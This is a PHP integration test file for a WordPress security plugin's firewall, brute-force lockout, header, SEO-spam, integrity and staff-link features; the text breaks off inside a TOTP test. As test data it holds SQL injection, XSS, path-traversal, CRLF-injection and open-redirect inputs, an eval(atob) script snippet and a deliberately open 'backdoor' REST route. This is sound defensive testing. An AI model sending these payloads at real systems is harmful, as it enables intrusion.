<?php

// GOD Security suite integration tests: firewall, anti-brute-force, headers, SEO security, anti-corruption, new routes audit, and dedicated staff panel links.

god_test( 'Security: DB tables, anti-lockout settings interlock & cryptographic recovery token', function () {
	global $wpdb;
	God_Seo_Security_Loader::maybe_upgrade();

	foreach ( array( 'god_seo_security_events', 'god_seo_security_rules', 'god_seo_staff_links' ) as $tbl ) {
		$full = $wpdb->prefix . $tbl;
		god_assert_same( $full, $wpdb->get_var( $wpdb->prepare( 'SHOW TABLES LIKE %s', $full ) ), 'Missing table: ' . $tbl );
	}

	$defaults = God_Seo_Security_Data::defaults();
	god_assert_same( 0, $defaults['hide_wp_login'] );
	god_assert_same( 0, $defaults['header_hsts'] );
	god_assert_same( 'off', $defaults['header_csp_mode'] );
	god_assert_same( 1, $defaults['waf_enabled'] );
	god_assert_same( 1, $defaults['brute_force_enabled'] );

	// Safety interlock: empty or reserved custom_login_slug forces hide_wp_login back off.
	$saved = God_Seo_Security_Data::save_settings(
		array(
			'hide_wp_login'     => 1,
			'custom_login_slug' => 'wp-admin',
		)
	);
	god_assert_same( '', $saved['custom_login_slug'] );
	god_assert_same( 0, $saved['hide_wp_login'] );

	// Cryptographic recovery token: bare flags rejected, valid token accepted + activates cookie transient.
	$raw_tok = God_Seo_Security_Loader::rotate_recovery_token();
	god_assert( strlen( $raw_tok ) >= 32, 'Recovery token length check' );
	god_assert( God_Seo_Security_Loader::verify_recovery_token( $raw_tok ), 'Valid recovery token verifies' );
	god_assert( ! God_Seo_Security_Loader::verify_recovery_token( '1' ), 'Bare "1" rejected' );
	god_assert( ! God_Seo_Security_Loader::verify_recovery_token( str_repeat( 'a', 40 ) ), 'Wrong token rejected' );

	$old_get    = $_GET;
	$old_cookie = $_COOKIE;
	$_GET['god_sec_recovery'] = '1';
	god_assert( ! God_Seo_Security_Loader::is_safe_mode(), 'Bare ?god_sec_recovery=1 must never unlock safe mode' );

	$_GET['god_sec_recovery'] = $raw_tok;
	god_assert( God_Seo_Security_Loader::is_safe_mode(), 'Valid recovery token unlocks safe mode' );
	$sig = (string) get_transient( 'god_sec_recovery_pass_sig' );
	god_assert( '' !== $sig, 'Recovery session transient issued consistently' );

	unset( $_GET['god_sec_recovery'] );
	$_COOKIE[ God_Seo_Security_Loader::RECOVERY_COOKIE ] = $sig;
	god_assert( God_Seo_Security_Loader::is_safe_mode(), 'Subsequent request with valid signed recovery cookie stays in safe mode' );

	// Rotating recovery token invalidates previous recovery cookie transient.
	God_Seo_Security_Loader::rotate_recovery_token();
	god_assert( ! God_Seo_Security_Loader::is_safe_mode(), 'Rotated recovery token invalidates prior cookie' );

	$_GET    = $old_get;
	$_COOKIE = $old_cookie;
} );

god_test( 'Security: binary IPv4/IPv6 CIDR matching & anti-XFF-spoofing client_ip()', function () {
	god_assert( God_Seo_Security_Firewall::ip_in_cidr( '192.168.10.42', '192.168.10.0/24' ), 'IPv4 /24 match' );
	god_assert( ! God_Seo_Security_Firewall::ip_in_cidr( '192.168.11.42', '192.168.10.0/24' ), 'IPv4 /24 miss' );
	god_assert( God_Seo_Security_Firewall::ip_in_cidr( '2001:db8:abcd::42', '2001:db8:abcd::/48' ), 'IPv6 /48 match' );
	god_assert( ! God_Seo_Security_Firewall::ip_in_cidr( '2001:db8:9999::1', '2001:db8:abcd::/48' ), 'IPv6 /48 miss' );
	god_assert( ! God_Seo_Security_Firewall::ip_in_cidr( '192.168.1.1', 'not-an-ip/24' ), 'Invalid CIDR rejected' );

	// Untrusted proxy cannot spoof X-Forwarded-For even when trust_proxy_headers=1.
	God_Seo_Security_Data::save_settings(
		array(
			'trust_proxy_headers' => 1,
			'trusted_proxies'     => "10.0.0.0/8\n172.16.0.0/12",
		)
	);
	$spoof = God_Seo_Security_Loader::client_ip(
		array(
			'REMOTE_ADDR'          => '198.51.100.10',
			'HTTP_X_FORWARDED_FOR' => '127.0.0.1, 8.8.8.8',
		)
	);
	god_assert_same( '198.51.100.10', $spoof, 'Forged XFF from untrusted peer must be ignored' );

	// Trusted CDN/proxy hop resolves the client hop right before trusted proxy.
	$real = God_Seo_Security_Loader::client_ip(
		array(
			'REMOTE_ADDR'          => '10.1.2.3',
			'HTTP_X_FORWARDED_FOR' => '203.0.113.77, 10.1.2.9',
		)
	);
	god_assert_same( '203.0.113.77', $real, 'Trusted proxy chain resolves real client IP' );

	God_Seo_Security_Data::save_settings( array( 'trust_proxy_headers' => 0, 'trusted_proxies' => '' ) );
} );

god_test( 'Security: anti-brute-force pre-hash lockout, escalation, honey user safety & math captcha', function () {
	$old_srv  = $_SERVER;
	$old_post = $_POST;

	God_Seo_Security_Data::save_settings(
		array(
			'brute_force_enabled'   => 1,
			'brute_max_attempts'    => 3,
			'brute_window_mins'     => 15,
			'brute_lockout_mins'    => 10,
			'brute_escalate'        => 1,
			'brute_honey_usernames' => "root\nadmin",
			'login_honeypot'        => 1,
			'login_math_captcha'    => 0,
		)
	);

	// Clear any prior test IP lockout transients before deterministic test assertions.
	foreach ( array( '203.0.113.88', '203.0.113.89', '203.0.113.90' ) as $tip ) {
		$th = God_Seo_Security_Loader::ip_hash( $tip );
		delete_transient( 'god_sec_bf_' . $th );
		delete_transient( 'god_sec_lock_' . $th );
		delete_transient( 'god_sec_esc_' . $th );
	}

	// 1. Brute-force failure accumulation -> pre-hash WP_Error lockout.
	$_SERVER['REMOTE_ADDR'] = '203.0.113.88';
	God_Seo_Security_Loader::reset_ip_cache();

	for ( $i = 0; $i < 3; $i++ ) {
		God_Seo_Security_Login::on_login_failed( 'unknown_user_' . $i, new WP_Error( 'incorrect_password', 'Bad pass' ) );
	}
	god_assert( God_Seo_Security_Login::lockout_remaining( '203.0.113.88' ) > 0, 'IP locked after brute threshold' );

	$blocked = God_Seo_Security_Login::check_brute_force_before_auth( null, 'validuser', 'somepass' );
	god_assert( is_wp_error( $blocked ) && 'god_sec_locked' === $blocked->get_error_code(), 'Pre-hash authenticate blocks locked IP' );

	// 2. Repeating strike escalates duration (10 -> 20 min).
	$esc_mins = God_Seo_Security_Login::apply_lockout( '203.0.113.88', 'second strike' );
	god_assert_same( 20, $esc_mins, 'Second lockout strike doubles lockout duration' );

	// 3. Clean success clears lockout & failure counter.
	$admin_id = god_make_user( 'administrator' );
	$admin    = get_user_by( 'id', $admin_id );
	God_Seo_Security_Login::on_login_success( $admin->user_login, $admin );
	god_assert_same( 0, God_Seo_Security_Login::lockout_remaining( '203.0.113.88' ), 'Successful login clears transient lockout' );

	// 4. Honey username trap NEVER triggers on an existing real WP user!
	$_SERVER['REMOTE_ADDR'] = '203.0.113.89';
	God_Seo_Security_Loader::reset_ip_cache();
	God_Seo_Security_Data::save_settings( array( 'brute_honey_usernames' => 'root,' . $admin->user_login ) );
	$real_check = God_Seo_Security_Login::check_brute_force_before_auth( null, $admin->user_login, 'pass' );
	god_assert( ! is_wp_error( $real_check ), 'Existing user cannot be locked out by honey username trap' );

	add_filter( 'god_sec_is_bot_login_surface', '__return_true' ); // As on wp-login.php.
	$trap_check = God_Seo_Security_Login::check_brute_force_before_auth( null, 'root', 'pass' );
	remove_filter( 'god_sec_is_bot_login_surface', '__return_true' );
	god_assert( is_wp_error( $trap_check ) && 'god_sec_honey_user' === $trap_check->get_error_code(), 'Nonexistent honey username triggers immediate ban' );

	// 5. Honeypot field traps automated bots.
	$_SERVER['REMOTE_ADDR']      = '203.0.113.90';
	God_Seo_Security_Loader::reset_ip_cache();
	$_POST['log']                = 'bot';
	$_POST['pwd']                = 'botpass';
	$_POST['god_sec_website_hp'] = 'https://spam-bot.example';
	$hp = God_Seo_Security_Login::check_brute_force_before_auth( null, 'bot', 'botpass' );
	god_assert( is_wp_error( $hp ) && 'god_sec_honeypot' === $hp->get_error_code(), 'Honeypot field catches form bots' );

	// 6. Math challenge with Persian numeral normalization & single-use token.
	$pair = God_Seo_Security_Login::create_math_challenge();
	$expected = (string) get_transient( 'god_sec_math_' . $pair['token'] );
	$persian  = str_replace( array( '0', '1', '2', '3', '4', '5', '6', '7', '8', '9' ), array( '۰', '۱', '۲', '۳', '۴', '۵', '۶', '۷', '۸', '۹' ), $expected );
	god_assert( God_Seo_Security_Login::verify_math_challenge( $pair['token'], $persian ), 'Math challenge accepts Persian digits' );
	god_assert( ! God_Seo_Security_Login::verify_math_challenge( $pair['token'], $persian ), 'Math challenge token is single-use' );

	// 7. XML-RPC risky methods removed & generic login error mask active.
	$methods = God_Seo_Security_Login::disable_risky_xmlrpc_methods( array( 'system.multicall' => 1, 'pingback.ping' => 1, 'wp.getPosts' => 1 ) );
	god_assert( ! isset( $methods['system.multicall'], $methods['pingback.ping'] ) && isset( $methods['wp.getPosts'] ), 'Risky XML-RPC methods stripped cleanly' );
	god_assert_not_contains( 'Lost your password', God_Seo_Security_Login::mask_login_error( 'ERROR: Invalid username. Lost your password?' ) );

	$_SERVER = $old_srv;
	$_POST   = $old_post;
	God_Seo_Security_Loader::reset_ip_cache();
} );

god_test( 'Security: dedicated Staff Panel Portals & atomic scoped Magic Access Links', function () {
	global $wpdb;
	$ed_id     = god_make_user( 'editor' );
	$author_id = god_make_user( 'author' );
	$ed_user   = get_user_by( 'id', $ed_id );
	$au_user   = get_user_by( 'id', $author_id );

	// 1. Dedicated Staff Login Portal with role + IP + max_uses + page scope.
	$portal = God_Seo_Security_Login::create_staff_link(
		array(
			'label'         => 'پورتال تیم محتوا',
			'link_mode'     => 'login_portal',
			'slug'          => 'content-team-portal-' . wp_rand( 100, 999 ),
			'allowed_roles' => 'editor',
			'allowed_ips'   => '203.0.113.50/32',
			'allowed_pages' => 'posts,media',
			'redirect_to'   => 'https://evil.example/phish',
			'max_uses'      => 2,
			'expires_hours' => 24,
		)
	);
	god_assert( ! empty( $portal['ok'] ) && ! empty( $portal['id'] ), 'Portal created successfully' );
	$table = $wpdb->prefix . 'god_seo_staff_links';
	$row   = $wpdb->get_row( $wpdb->prepare( "SELECT * FROM {$table} WHERE id = %d", (int) $portal['id'] ), ARRAY_A );

	// Validate open-redirect strip inside resolve_staff_redirect().
	god_assert_not_contains( 'evil.example', God_Seo_Security_Login::resolve_staff_redirect( array( 'redirect_to' => '//evil.example/foo' ) ) );
	god_assert_contains( 'wp-admin', God_Seo_Security_Login::resolve_staff_redirect( array( 'redirect_to' => 'https://evil.example/phish' ) ) );

	// Reject wrong IP & wrong role; allow matching role+IP.
	$bad_ip   = God_Seo_Security_Login::validate_staff_portal_user( $row, $ed_user, '198.51.100.2' );
	god_assert( is_wp_error( $bad_ip ) && 'god_sec_link_ip' === $bad_ip->get_error_code(), 'Portal blocks unauthorized IP' );
	$bad_role = God_Seo_Security_Login::validate_staff_portal_user( $row, $au_user, '203.0.113.50' );
	god_assert( is_wp_error( $bad_role ) && 'god_sec_role_mismatch' === $bad_role->get_error_code(), 'Portal blocks mismatched role' );
	god_assert( true === God_Seo_Security_Login::validate_staff_portal_user( $row, $ed_user, '203.0.113.50' ), 'Matching role & IP allowed' );

	// Toggle pause -> blocked; resume -> allowed; revoke -> permanent block.
	God_Seo_Security_Login::mutate_staff_link( $portal['id'], 'toggle' );
	$paused_row = $wpdb->get_row( $wpdb->prepare( "SELECT * FROM {$table} WHERE id = %d", (int) $portal['id'] ), ARRAY_A );
	god_assert( is_wp_error( God_Seo_Security_Login::check_link_constraints( $paused_row, '203.0.113.50' ) ), 'Paused link rejects access' );
	God_Seo_Security_Login::mutate_staff_link( $portal['id'], 'toggle' );
	God_Seo_Security_Login::mutate_staff_link( $portal['id'], 'revoke' );
	$re_enable = God_Seo_Security_Login::mutate_staff_link( $portal['id'], 'toggle' );
	god_assert( empty( $re_enable['ok'] ), 'Revoked link cannot be re-enabled' );

	// 2. Magic Access Link: SHA-256 hash-only DB storage + atomic single-use enforcement.
	$magic = God_Seo_Security_Login::create_staff_link(
		array(
			'label'         => 'ورود یکبار مصرف پشتیبان',
			'link_mode'     => 'magic_access',
			'user_id'       => $ed_id,
			'allowed_ips'   => '203.0.113.50/32',
			'allowed_pages' => 'posts,seo',
			'redirect_to'   => 'edit.php',
			'max_uses'      => 1,
			'expires_hours' => 12,
		)
	);
	god_assert( ! empty( $magic['ok'] ), 'Magic link created cleanly' );
	$parts     = explode( '/access/', $magic['url'] );
	$raw_magic = isset( $parts[1] ) ? $parts[1] : '';
	god_assert( strlen( $raw_magic ) >= 32, 'Magic URL carries high-entropy secret' );

	$mrow = $wpdb->get_row( $wpdb->prepare( "SELECT * FROM {$table} WHERE id = %d", (int) $magic['id'] ), ARRAY_A );
	god_assert_same( hash( 'sha256', $raw_magic ), $mrow['token_hash'], 'Database stores SHA-256 hash, never plaintext token' );

	god_assert( is_wp_error( God_Seo_Security_Login::consume_magic_token( $raw_magic, '198.51.100.1', false ) ), 'Magic link denies unlisted IP without burning use' );

	$first = God_Seo_Security_Login::consume_magic_token( $raw_magic, '203.0.113.50', false );
	god_assert( is_array( $first ) && ! empty( $first['ok'] ) && (int) $first['user']->ID === $ed_id, 'First atomic consumption succeeds' );

	$second = God_Seo_Security_Login::consume_magic_token( $raw_magic, '203.0.113.50', false );
	god_assert( is_wp_error( $second ) && 'god_sec_link_exhausted' === $second->get_error_code(), 'Second use rejected atomically when max_uses=1' );

	// 3. Page Scope Isolation Guard (including post.php?post={product_id} cross-CPT bypass prevention!).
	$prod_post = wp_insert_post(
		array(
			'post_type'   => 'page',
			'post_title'  => 'Scoped Target Check',
			'post_status' => 'publish',
		)
	);
	$scopes = array( 'posts', 'seo' );
	god_assert( God_Seo_Security_Login::is_admin_request_in_scope( $scopes, 'edit.php', array() ), 'Posts scope allows edit.php' );
	god_assert( God_Seo_Security_Login::is_admin_request_in_scope( $scopes, 'admin.php', array( 'page' => 'god-seo-titles' ) ), 'SEO scope allows god-seo admin page' );
	god_assert( ! God_Seo_Security_Login::is_admin_request_in_scope( $scopes, 'users.php', array() ), 'Scoped staff blocked from users.php' );
	god_assert( ! God_Seo_Security_Login::is_admin_request_in_scope( $scopes, 'options-general.php', array() ), 'Scoped staff blocked from options-general.php' );
	god_assert( ! God_Seo_Security_Login::is_admin_request_in_scope( $scopes, 'upload.php', array() ), 'Scoped staff blocked from media library when unlisted' );
	god_assert( ! God_Seo_Security_Login::is_admin_request_in_scope( $scopes, 'edit.php', array( 'post_type' => 'product' ) ), 'Scoped staff blocked from Woo products' );
	god_assert( ! God_Seo_Security_Login::is_admin_request_in_scope( array( 'products' ), 'post.php', array( 'post' => $prod_post ) ), 'Products-only staff cannot edit non-product post ID via post.php' );
	wp_delete_post( $prod_post, true );
} );

god_test( 'Security: HTTP security headers, CRLF stripping & SSL-conditional HSTS', function () {
	God_Seo_Security_Data::save_settings(
		array(
			'headers_enabled'        => 1,
			'header_xfo'             => 'DENY',
			'header_nosniff'         => 1,
			'header_referrer'        => 'same-origin',
			'header_hsts'            => 1,
			'header_hsts_subdomains' => 1,
			'header_csp_mode'        => 'report_only',
			'header_permissions'     => "camera=()\r\nX-CRLF-Evil: injected",
		)
	);

	$http_hdrs = God_Seo_Security_Firewall::build_security_headers( false );
	god_assert_same( 'DENY', $http_hdrs['X-Frame-Options'] );
	god_assert_same( 'nosniff', $http_hdrs['X-Content-Type-Options'] );
	god_assert( ! isset( $http_hdrs['Strict-Transport-Security'] ), 'HSTS must never be sent over plain HTTP' );
	god_assert( isset( $http_hdrs['Content-Security-Policy-Report-Only'] ), 'Report-Only CSP header emitted' );
	god_assert( false === strpos( $http_hdrs['Permissions-Policy'], "\r" ) && false === strpos( $http_hdrs['Permissions-Policy'], "\n" ), 'CR/LF stripped from headers cleanly' );

	$https_hdrs = God_Seo_Security_Firewall::build_security_headers( true );
	god_assert_same( 'max-age=31536000; includeSubDomains', $https_hdrs['Strict-Transport-Security'] );

	God_Seo_Security_Data::save_settings( array( 'header_csp_mode' => 'enforce' ) );
	$enf_hdrs = God_Seo_Security_Firewall::build_security_headers( true );
	god_assert( isset( $enf_hdrs['Content-Security-Policy'] ) && ! isset( $enf_hdrs['Content-Security-Policy-Report-Only'] ), 'Enforce CSP mode switches header name' );

	// Restore safe defaults for remaining tests.
	God_Seo_Security_Data::save_settings( array( 'header_csp_mode' => 'off', 'header_hsts' => 0 ) );
} );

god_test( 'Security: Firewall WAF, IP allowlist override, auto-ban scoring & Panic Lockdown', function () {
	$old_srv = $_SERVER;
	$_SERVER['REMOTE_ADDR'] = '198.51.100.99';
	God_Seo_Security_Loader::reset_ip_cache();

	// Self-ban guard refuses manual ban on own IP without force flag.
	$self_ban = God_Seo_Security_Data::add_rule( 'block', '198.51.100.99', 'accidental self lock', 'manual' );
	god_assert( empty( $self_ban['ok'] ), 'Manual self-ban is safely rejected' );

	// Block /24 CIDR while allowlisting a specific IP inside it: allow rule wins.
	God_Seo_Security_Data::add_rule( 'block', '192.0.2.0/24', 'bad subnet', 'manual' );
	God_Seo_Security_Data::add_rule( 'allow', '192.0.2.5', 'trusted office', 'manual' );

	$allow_res = God_Seo_Security_Firewall::evaluate_request( array( 'ip' => '192.0.2.5', 'uri' => '/wp-login.php', 'query' => '', 'method' => 'POST', 'ua' => 'sqlmap' ) );
	god_assert_same( 'allowlisted', $allow_res['code'], 'Allowlist overrides blocklist and WAF cleanly' );

	$blk_res = God_Seo_Security_Firewall::evaluate_request( array( 'ip' => '192.0.2.6', 'uri' => '/', 'query' => '', 'method' => 'GET', 'ua' => 'Mozilla' ) );
	god_assert( ! $blk_res['allow'] && 'ip_blocked' === $blk_res['code'] && 403 === $blk_res['status'], 'Blocked CIDR denies other subnet IPs' );

	// WAF signature coverage: .env probe, LFI traversal, SQLi, XSS, scanner UA.
	$probes = array(
		array( 'uri' => '/.env', 'query' => '', 'ua' => 'Mozilla', 'expect' => 'waf_probe' ),
		array( 'uri' => '/wp-config.php~', 'query' => '', 'ua' => 'Mozilla', 'expect' => 'waf_probe' ),
		array( 'uri' => '/', 'query' => 'file=../../etc/passwd', 'ua' => 'Mozilla', 'expect' => 'waf_traversal' ),
		array( 'uri' => '/shop/', 'query' => 'id=1+UNION+ALL+SELECT+1,2,3', 'ua' => 'Mozilla', 'expect' => 'waf_payload' ),
		array( 'uri' => '/', 'query' => 'q=%3Cscript%3Ealert(1)%3C%2Fscript%3E', 'ua' => 'Mozilla', 'expect' => 'waf_payload' ),
		array( 'uri' => '/', 'query' => '', 'ua' => 'sqlmap/1.8', 'expect' => 'waf_scanner' ),
	);
	foreach ( $probes as $case ) {
		$r = God_Seo_Security_Firewall::evaluate_request(
			array(
				'ip'            => '198.51.100.70',
				'uri'           => $case['uri'],
				'query'         => $case['query'],
				'method'        => 'GET',
				'ua'            => $case['ua'],
				'is_user_admin' => false,
			)
		);
		god_assert( ! $r['allow'] && $case['expect'] === $r['code'], 'WAF blocked ' . $case['expect'] . ' for ' . $case['uri'] . '?' . $case['query'] );
	}

	// Clean crawler / normal request passes WAF.
	$bot_ok = God_Seo_Security_Firewall::evaluate_request(
		array( 'ip' => '66.249.66.1', 'uri' => '/sample-post/', 'query' => '', 'method' => 'GET', 'ua' => 'Googlebot/2.1', 'is_user_admin' => false )
	);
	god_assert( $bot_ok['allow'], 'Verified SEO crawler normal page passes WAF' );

	// Suspicious hit score auto-bans IP when threshold exceeded.
	God_Seo_Security_Data::save_settings( array( 'waf_auto_ban_score' => 5 ) );
	delete_transient( 'god_sec_score_' . God_Seo_Security_Loader::ip_hash( '198.51.100.71' ) );
	God_Seo_Security_Firewall::record_suspicious_hit( '198.51.100.71', 3, 'probe 1' );
	God_Seo_Security_Firewall::record_suspicious_hit( '198.51.100.71', 3, 'probe 2' );
	$auto_blk = God_Seo_Security_Firewall::evaluate_request( array( 'ip' => '198.51.100.71', 'uri' => '/', 'query' => '', 'method' => 'GET', 'ua' => 'Mozilla' ) );
	god_assert( ! $auto_blk['allow'] && 'ip_blocked' === $auto_blk['code'], 'Suspicious hit scoring auto-bans offending IP' );

	// Panic Lockdown blocks guest mutations/logins (503) + puts snippets into safe mode while allowing admins.
	God_Seo_Security_Data::save_settings( array( 'panic_lockdown' => 1 ) );
	$guest_post = God_Seo_Security_Firewall::evaluate_request( array( 'ip' => '198.51.100.72', 'uri' => '/wp-comments-post.php', 'query' => '', 'method' => 'POST', 'ua' => 'Mozilla', 'is_user_admin' => false ) );
	god_assert( ! $guest_post['allow'] && 503 === $guest_post['status'], 'Panic lockdown returns 503 for guest POST mutations' );
	$admin_post = God_Seo_Security_Firewall::evaluate_request( array( 'ip' => '198.51.100.72', 'uri' => '/wp-admin/post.php', 'query' => '', 'method' => 'POST', 'ua' => 'Mozilla', 'is_user_admin' => true ) );
	god_assert( $admin_post['allow'], 'Panic lockdown keeps admin mutations operational' );
	god_assert( (bool) apply_filters( 'god_seo_snippets_safe_mode', false ), 'Panic lockdown pauses GOD Coder snippets' );

	God_Seo_Security_Data::save_settings( array( 'panic_lockdown' => 0 ) );
	$_SERVER = $old_srv;
	God_Seo_Security_Loader::reset_ip_cache();
} );

god_test( 'Security: SEO Security Shield (search spam, tamper scanner), file edit lock & REST hardening', function () {
	God_Seo_Security_Data::save_settings( array( 'seo_block_search_spam' => 1, 'disallow_file_edit' => 1, 'seo_block_rest_users' => 1 ) );

	// Search spam + Japanese hack blocked on fa_IR while genuine Persian query allowed.
	$ok_q = God_Seo_Security_Seo::evaluate_seo_request( 'آموزش سئو وردپرس', 'Mozilla/5.0', 'fa_IR' );
	god_assert( $ok_q['allow'], 'Normal Persian search passes SEO Shield' );

	$spam_link = God_Seo_Security_Seo::evaluate_seo_request( 'buy cheap viagra http://spam.example', '', 'fa_IR' );
	god_assert( ! $spam_link['allow'] && 403 === $spam_link['status'], 'Search spam URL/pharma blocked' );

	$jp_hack = God_Seo_Security_Seo::evaluate_seo_request( 'パチンコオンラインカジノ', '', 'fa_IR' );
	god_assert( ! $jp_hack['allow'] && 410 === $jp_hack['status'], 'Japanese keyword hack pattern blocked with 410 on non-Japanese site' );

	// Content & blog_public tamper scanner detects hidden link/script & de-indexation.
	$old_pub = get_option( 'blog_public', '1' );
	update_option( 'blog_public', '0' );
	$bad_post = wp_insert_post(
		array(
			'post_type'    => 'post',
			'post_status'  => 'publish',
			'post_title'   => 'Tamper Probe',
			'post_content' => '<div style="display:none"><a href="https://casino.example">buy</a></div><script>eval(atob("YWxlcnQoMSk="))</script>',
		)
	);
	$scan = God_Seo_Security_Seo::scan_seo_integrity( 50 );
	update_option( 'blog_public', $old_pub );
	wp_delete_post( $bad_post, true );
	god_assert( $scan['findings_count'] >= 2, 'SEO integrity scanner flags blog_public=0 and injected script/cloaked link' );

	// Capability lock for DISALLOW_FILE_EDIT.
	god_as_user( 'administrator' );
	god_assert( ! current_user_can( 'edit_plugins' ) && ! current_user_can( 'edit_themes' ), 'disallow_file_edit blocks theme/plugin file editing caps' );

	// Unauthenticated /wp/v2/users REST enumeration blocked cleanly.
	wp_set_current_user( 0 );
	$users_resp = god_rest( 'GET', '/wp/v2/users' );
	god_assert_same( 401, $users_resp->get_status(), 'Anonymous /wp/v2/users returns 401' );

	// Hardened existing REST endpoints: invalid redirect code clamped & dangerous javascript: scheme stripped cleanly.
	god_as_user( 'administrator' );
	$bad_redir = god_rest( 'POST', '/god-seo/v1/redirections', array( 'source_url' => '/old-sec-probe', 'target_url' => 'javascript:alert(1)', 'header_code' => 999 ) );
	$redir_ok  = $bad_redir->get_data();
	global $wpdb;
	if ( is_array( $redir_ok ) && ! empty( $redir_ok['id'] ) ) {
		$saved_rd = $wpdb->get_row( $wpdb->prepare( "SELECT target_url, header_code FROM {$wpdb->prefix}god_seo_redirections WHERE id = %d", (int) $redir_ok['id'] ), ARRAY_A );
		$wpdb->delete( $wpdb->prefix . 'god_seo_redirections', array( 'id' => (int) $redir_ok['id'] ) );
		god_assert( is_array( $saved_rd ) && '' === (string) $saved_rd['target_url'] && '301' === (string) $saved_rd['header_code'], 'Redirection endpoint strips javascript: scheme and clamps header_code 999 to 301' );
	} else {
		god_assert( $bad_redir->get_status() >= 400 || empty( $redir_ok['success'] ), 'Redirection endpoint rejects dangerous scheme/code' );
	}
} );

god_test( 'Security: anti-corruption (.htaccess backup/rollback, integrity scan) & new routes auditor', function () {
	// 1. Plugin file baseline & rogue uploads PHP scan.
	$base = God_Seo_Security_Integrity::save_file_baseline();
	god_assert( ! empty( $base['ok'] ) && $base['count'] >= 20, 'SHA-256 baseline recorded' );

	$uploads = wp_upload_dir();
	$up_dir  = ! empty( $uploads['basedir'] ) ? $uploads['basedir'] : ( WP_CONTENT_DIR . '/uploads' );
	wp_mkdir_p( $up_dir );
	$rogue = trailingslashit( $up_dir ) . 'god-sec-test-probe.php';
	file_put_contents( $rogue, "<?php // benign test probe\n" );
	$scan = God_Seo_Security_Integrity::scan_integrity();
	@unlink( $rogue );

	god_assert_same( array(), $scan['modified_files'], 'No modified plugin files right after baseline' );
	god_assert( ! empty( $scan['rogue_uploads_php'] ), 'Uploads scanner detected rogue .php file inside wp-content/uploads' );

	// 2. Reversible uploads .htaccess lock & exact prior state rollback.
	$hta      = trailingslashit( $up_dir ) . '.htaccess';
	$had_hta  = file_exists( $hta );
	$orig_hta = $had_hta ? (string) file_get_contents( $hta ) : null;
	delete_option( God_Seo_Security_Data::HTA_BAK_OPT );

	file_put_contents( $hta, "# existing custom rule\n" );
	$app = God_Seo_Security_Integrity::apply_uploads_protection();
	god_assert( ! empty( $app['ok'] ), 'Applied uploads .htaccess protection' );
	$written = (string) file_get_contents( $hta );
	god_assert_contains( 'god-security-uploads', $written );
	god_assert_contains( '# existing custom rule', $written );

	$rest = God_Seo_Security_Integrity::restore_uploads_htaccess();
	god_assert( ! empty( $rest['ok'] ), 'Restored uploads .htaccess cleanly' );
	god_assert_same( "# existing custom rule\n", (string) file_get_contents( $hta ), 'Rollback restored exact prior .htaccess content' );

	if ( $had_hta ) {
		file_put_contents( $hta, $orig_hta );
	} else {
		@unlink( $hta );
	}

	// 3. Complete Audit of New Routes (baseline diff + risky public route quarantine).
	God_Seo_Security_Integrity::save_route_baseline();
	register_rest_route(
		'god-test-evil/v1',
		'/backdoor',
		array(
			'methods'             => 'POST',
			'callback'            => '__return_empty_array',
			'permission_callback' => '__return_true',
		)
	);
	$audit = God_Seo_Security_Integrity::audit_routes();
	god_assert( $audit['new_count'] >= 1 && $audit['risky_count'] >= 1, 'Auditor flagged newly added risky REST route' );

	$found_new = false;
	foreach ( $audit['rest_rows'] as $rr ) {
		if ( '/god-test-evil/v1/backdoor' === $rr['route'] ) {
			$found_new = ( ! empty( $rr['is_new'] ) && 'high' === $rr['risk'] );
			break;
		}
	}
	god_assert( $found_new, 'Newly added route marked is_new + high risk' );

	// Quarantine protects route from non-admins; protects /god-seo/ from self-quarantine.
	$self_q = God_Seo_Security_Integrity::toggle_route_quarantine( 'rest', '/god-seo/v1' );
	god_assert( empty( $self_q['ok'] ), 'Internal GOD Plugin routes cannot be self-quarantined' );

	$q_on = God_Seo_Security_Integrity::toggle_route_quarantine( 'rest', '/god-test-evil/v1' );
	god_assert( ! empty( $q_on['ok'] ), 'Quarantined risky route prefix' );
	wp_set_current_user( 0 );
	$q_res = god_rest( 'POST', '/god-test-evil/v1/backdoor' );
	god_assert_same( 403, $q_res->get_status(), 'Quarantined REST route returns 403 for non-admins' );
	God_Seo_Security_Integrity::toggle_route_quarantine( 'rest', '/god-test-evil/v1' );
} );

god_test( 'Security: Growth REST capability gates & all 7 security reports/actions', function () {
	$reports = array( 'security', 'security-login', 'security-staff', 'security-ips', 'security-headers', 'security-seo', 'security-audit' );
	god_as_user( 'editor' );
	foreach ( $reports as $tab ) {
		$r = god_rest( 'GET', '/god-seo/v1/growth/report/' . $tab );
		god_assert_same( 403, $r->get_status(), 'Editor denied access to ' . $tab );
	}
	$denied_act = god_rest( 'POST', '/god-seo/v1/growth/action', array( 'action' => 'sec_rotate_recovery', 'args' => array() ) );
	god_assert_same( 403, $denied_act->get_status(), 'Editor cannot execute security actions' );

	god_as_user( 'administrator' );
	foreach ( $reports as $tab ) {
		$r    = god_rest( 'GET', '/god-seo/v1/growth/report/' . $tab );
		$data = $r->get_data();
		god_assert_same( 200, $r->get_status(), 'Admin loads report ' . $tab );
		god_assert( is_array( $data ) && ! empty( $data['title'] ), 'Report payload contains structured title for ' . $tab );
	}
	$ok_act = god_rest( 'POST', '/god-seo/v1/growth/action', array( 'action' => 'sec_rotate_recovery', 'args' => array() ) );
	$act_d  = $ok_act->get_data();
	god_assert( 200 === $ok_act->get_status() && ! empty( $act_d['ok'] ) && false !== strpos( $act_d['output'], 'god_sec_recovery=' ), 'Admin rotates emergency recovery URL via Growth REST action' );

	$scan_act = god_rest( 'POST', '/god-seo/v1/growth/action', array( 'action' => 'sec_malware_scan', 'args' => array() ) );
	god_assert( 200 === $scan_act->get_status() && ! empty( $scan_act->get_data()['ok'] ), 'Admin runs malware scan action cleanly' );

	$csv_act = god_rest( 'POST', '/god-seo/v1/growth/action', array( 'action' => 'sec_export_events_csv', 'args' => array() ) );
	$csv_d   = $csv_act->get_data();
	god_assert( 200 === $csv_act->get_status() && ! empty( $csv_d['download']['content'] ), 'Admin downloads security events CSV action cleanly' );
} );

god_test( 'Security: RFC 6238 TOTP 2FA, replay guard, backup codes & login challenge', function () {
	$old_post = $_POST;
	$old_get  = $_GET;
	$ed_id    = god_make_user( 'editor' );
	$ed_user  = get_user_by( 'id', $ed_id );
	God_Seo_Security_Data::save_settings( array( 'totp_enabled' => 1 ) );

	$prep = God_Seo_Security_Totp::begin_setup( $ed_id );
	god_assert( ! empty( $prep['ok'] ) && strlen( $prep['secret'] ) >= 16 && false !== strpos( $prep['uri'], 'otpauth://totp/' ), 'TOTP setup generates valid Base32 secret and otpauth URI' );

